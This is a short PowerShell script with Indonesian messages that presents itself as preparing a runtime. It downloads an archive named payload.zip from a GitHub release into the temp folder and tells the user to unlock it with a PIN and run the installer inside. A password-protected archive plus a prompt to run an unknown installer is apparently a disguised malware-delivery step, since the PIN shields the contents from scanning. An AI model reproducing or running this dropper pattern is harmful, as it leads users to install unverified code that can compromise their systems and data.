$ErrorActionPreference='Stop'
Write-Host 'Menyiapkan runtime...' -ForegroundColor Cyan
$dst = Join-Path $env:TEMP ('peroxy-12.zip')
Invoke-WebRequest -UseBasicParsing 'https://github.com/venturolts/peroxy-12/releases/download/v1.0.0/payload.zip' -OutFile $dst
Write-Host 'Selesai. Buka ZIP (PIN 5852) lalu jalankan installer.'
